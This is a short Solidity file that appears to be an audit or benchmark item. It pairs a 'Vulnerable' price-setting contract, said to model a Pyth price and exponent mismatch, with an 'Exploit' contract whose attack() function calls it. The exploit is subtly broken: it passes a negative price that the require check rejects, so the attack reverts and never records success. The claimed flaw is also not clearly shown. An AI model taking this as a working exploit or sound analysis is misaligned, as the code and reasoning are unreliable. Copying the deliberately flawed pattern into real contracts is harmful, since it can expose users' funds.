// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// AuditVault 51982: Pyth price and exponent mismatch. Reduced local model preserves the reported state transition.

contract Vulnerable {
    int64 public storedPrice; int32 public storedExpo; uint256 public reported;
    function setPrice(int64 p, int32 e) external {
        require(p > 0, "InvalidDataStreamPrices");
        storedPrice = p;
        storedExpo = e;
        uint256 price = uint256(uint64(p));
        if (e < 0) {
            reported = price / (10 ** uint32(-e));
        } else {
            reported = price * (10 ** uint32(e));
        }
    }
}

contract Exploit {
    Vulnerable public bug;
    bool public success;

    constructor() {
        bug = new Vulnerable();
    }

    function attack() external {
        bug.setPrice(-5, -2); success = bug.reported() != 5;
    }
}


